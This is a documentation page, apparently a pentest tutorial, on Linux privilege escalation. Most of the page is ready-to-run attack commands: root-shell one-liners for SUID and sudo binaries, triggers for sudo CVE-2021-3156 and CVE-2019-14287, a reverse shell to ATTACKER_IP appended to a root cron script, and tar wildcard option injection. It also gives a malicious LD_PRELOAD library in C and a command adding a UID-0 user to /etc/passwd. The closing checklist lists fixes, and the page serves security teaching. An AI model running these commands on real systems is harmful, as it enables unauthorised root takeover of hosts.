---
title: Privilege escalation
description: Linux privilege escalation techniques — SUID, sudo, cron jobs, capabilities, kernel exploits and automated enumeration tools.
---

## Privilege escalation {#intro}

**Privilege escalation** consists of obtaining a higher access level than the one initially granted. It is a crucial step after gaining initial access to a system.

| Type           | Description                               | Example                                  |
| -------------- | ----------------------------------------- | ---------------------------------------- |
| **Vertical**   | Moving from a standard user to root/admin | `www-data` → `root`                      |
| **Horizontal** | Accessing another user's account          | `user1` → `user2` (same privilege level) |

```
   Vertical escalation:                  Horizontal escalation:
   ─────────────────────                ──────────────────────

    ┌──────────┐                         ┌──────────┐       ┌──────────┐
    │   root   │   ←  goal               │  user1   │  ──>  │  user2   │
    └──────────┘                         └──────────┘       └──────────┘
          ▲                                 (same privilege level)
   ┌──────┴─────┐
   │  www-data  │  ←  initial access
   └────────────┘
```

## SUID / SGID {#suid}

Binaries with the **SUID** (Set User ID) bit run with the privileges of the file's owner (often root), regardless of the user who launches them.

### Finding SUID binaries

```bash
# Find all SUID binaries on the system
find / -perm -4000 -type f 2>/dev/null

# Find SGID binaries
find / -perm -2000 -type f 2>/dev/null

# Find both SUID and SGID
find / -perm -u=s -o -perm -g=s -type f 2>/dev/null
```

### Exploitation with GTFOBins

[GTFOBins](https://gtfobins.github.io/) is a database of Unix binaries that can be exploited to bypass security restrictions.

```bash
# Example: /usr/bin/find has SUID bit set
# Spawn a root shell via find
find . -exec /bin/sh -p \; -quit

# Example: /usr/bin/python3 has SUID bit set
python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'

# Example: /usr/bin/vim has SUID bit set
vim -c ':!/bin/sh'

# Example: /usr/bin/nmap (old versions with interactive mode)
nmap --interactive
!sh
```

### Common exploitable SUID binaries

| Binary   | Exploitation command                                        |
| -------- | ----------------------------------------------------------- |
| `bash`   | `bash -p`                                                   |
| `find`   | `find . -exec /bin/sh -p \; -quit`                          |
| `python` | `python -c 'import os; os.setuid(0); os.system("/bin/sh")'` |
| `vim`    | `vim -c ':!/bin/sh'`                                        |
| `cp`     | Overwrite `/etc/passwd` or `/etc/shadow`                    |
| `wget`   | Download and replace system files                           |

## Sudo {#sudo}

### Checking sudo permissions

```bash
# List sudo permissions for the current user
sudo -l
```

Example output:

```
User www-data may run the following commands on target:
    (ALL) NOPASSWD: /usr/bin/vim
    (root) NOPASSWD: /usr/bin/find
    (ALL, !root) /bin/bash
```

### Exploitation

```bash
# If vim is allowed via sudo
sudo vim -c ':!/bin/sh'

# If find is allowed via sudo
sudo find / -exec /bin/sh \; -quit

# If python3 is allowed via sudo
sudo python3 -c 'import os; os.system("/bin/sh")'

# If env is allowed via sudo (LD_PRELOAD attack)
# See LD_PRELOAD section below

# If tar is allowed via sudo
sudo tar cf /dev/null test --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

### Sudo version exploits

```bash
# Check sudo version
sudo --version

# CVE-2021-3156 (Baron Samedit) - sudo < 1.9.5p2
# Heap buffer overflow allowing any user to get root
sudoedit -s '\' $(python3 -c 'print("A"*1000)')

# CVE-2019-14287 - sudo < 1.8.28
# Bypass (ALL, !root) restriction with UID -1
sudo -u#-1 /bin/bash
```

## Cron jobs {#cron}

**Cron jobs** run periodically with the privileges of their owner. If a script run by root is writable by a standard user, this is a direct privilege escalation.

```bash
# List system cron jobs
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.daily/

# List user cron jobs
crontab -l

# Monitor running processes to discover cron jobs (with pspy)
./pspy64
```

### Exploitation

```bash
# If a cron job runs /opt/scripts/backup.sh as root
# and the script is writable by your user:
echo '/bin/bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' >> /opt/scripts/backup.sh

# PATH manipulation: if a cron job calls a command without full path
# Create a malicious script with the same name in a directory
# that appears earlier in PATH
echo '#!/bin/bash' > /tmp/tar
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /tmp/tar
chmod +x /tmp/tar
# Wait for cron to execute, then:
/tmp/rootbash -p
```

### Wildcards

Some cron jobs use wildcards (`*`) that can be exploited:

```bash
# If a cron job runs: tar czf /backup/archive.tar.gz *
# Create files whose names are interpreted as tar options
echo '' > '--checkpoint=1'
echo '' > '--checkpoint-action=exec=sh shell.sh'
```

## Capabilities {#capabilities}

Linux **capabilities** grant specific privileges to a binary without making it SUID root.

```bash
# Find binaries with capabilities
getcap -r / 2>/dev/null
```

### Exploitable capabilities

| Capability         | Exploitation                         |
| ------------------ | ------------------------------------ |
| `cap_setuid`       | Change the process UID → become root |
| `cap_setgid`       | Change the process GID               |
| `cap_dac_override` | Bypass file permissions (read/write) |
| `cap_net_raw`      | Capture network packets (sniffing)   |
| `cap_sys_admin`    | Mount file systems, etc.             |

```bash
# Example: python3 with cap_setuid
# getcap shows: /usr/bin/python3 = cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

## Kernel exploits {#kernel}

Kernel exploits target vulnerabilities in the Linux kernel to gain root access.

```bash
# Check kernel version
uname -a
uname -r
cat /etc/os-release

# Search for known exploits
searchsploit linux kernel <version> privilege escalation

# Popular kernel exploits:
# - Dirty COW (CVE-2016-5195) — Linux < 4.8.3
# - Dirty Pipe (CVE-2022-0847) — Linux 5.8 - 5.16.11
# - PwnKit (CVE-2021-4034) — pkexec (polkit)
# - GameOver(lay) (CVE-2023-2640) — Ubuntu OverlayFS
```

> **Warning**: Kernel exploits can crash the system. Use them as a last resort and with caution during a pentest.

## Writable /etc/passwd {#passwd}

If `/etc/passwd` is writable (incorrect permissions), a root user can be added:

```bash
# Check permissions
ls -la /etc/passwd

# If writable, generate a password hash
openssl passwd -1 -salt xyz password123

# Add a new root user (UID 0, GID 0)
echo 'hacker:$1$xyz$tGGvE5rLgFVPQ0JMKIuEQ0:0:0:root:/root:/bin/bash' >> /etc/passwd

# Switch to the new user
su hacker
# Password: password123
```

## Environment variables {#env}

### LD_PRELOAD {#ldpreload}

If `sudo` is configured with `env_keep+=LD_PRELOAD`, a malicious library can be loaded:

```c
// shell.c - Shared library that spawns a root shell
#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0, 0, 0);
    system("/bin/bash -p");
}
```

```bash
# Compile the shared library
gcc -fPIC -shared -nostartfiles -o /tmp/shell.so shell.c

# Run any allowed sudo command with LD_PRELOAD
sudo LD_PRELOAD=/tmp/shell.so /usr/bin/find
```

### PATH hijacking {#path}

If a SUID program or a script run by root calls a command without an absolute path:

```bash
# If a SUID binary calls "service" without full path:
echo '/bin/bash -p' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH
# Run the SUID binary — it will execute /tmp/service instead of /usr/sbin/service
```

## Enumeration tools {#enumtools}

### LinPEAS {#linpeas}

**LinPEAS** is the most complete enumeration script. It automatically checks hundreds of escalation vectors.

```bash
# Download LinPEAS
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh

# Run it on the target
chmod +x linpeas.sh
./linpeas.sh

# Redirect output for analysis
./linpeas.sh | tee linpeas_output.txt
```

### LinEnum {#linenum}

```bash
# Download and run LinEnum
curl -L https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -o linenum.sh
chmod +x linenum.sh
./linenum.sh -t
```

## Enumeration checklist {#checklist}

| Vector                | How to check                    | How to exploit             | How to fix                         |
| --------------------- | ------------------------------- | -------------------------- | ---------------------------------- |
| SUID/SGID             | `find / -perm -4000`            | GTFOBins                   | Remove unnecessary SUID bits       |
| Sudo                  | `sudo -l`                       | GTFOBins, sudo exploits    | Restrict permissions               |
| Cron jobs             | `/etc/crontab`, `pspy`          | Modify scripts, PATH       | Strict permissions, absolute paths |
| Capabilities          | `getcap -r /`                   | GTFOBins                   | Remove unnecessary capabilities    |
| Kernel                | `uname -a`                      | searchsploit               | Update the kernel                  |
| /etc/passwd           | `ls -la /etc/passwd`            | Add a root user            | 644 permissions                    |
| Sensitive files       | `find / -writable`              | Overwrite configs          | Correct permissions                |
| Environment variables | `sudo -l` (env_keep)            | LD_PRELOAD, PATH hijacking | Do not preserve LD_PRELOAD         |
| Passwords             | `cat /etc/shadow`, config files | Crack the hashes           | Strong passwords, bcrypt           |

## Going further {#next}

- [Hash cracking](/en/help/hacking/hashing) — crack hashes retrieved with Hashcat and John
- [Network attacks](/en/help/hacking/network) — pivoting and lateral movement
- [Toolbox](/en/help/hacking/tools) — LinPEAS, pspy, Chisel and other post-exploitation tools
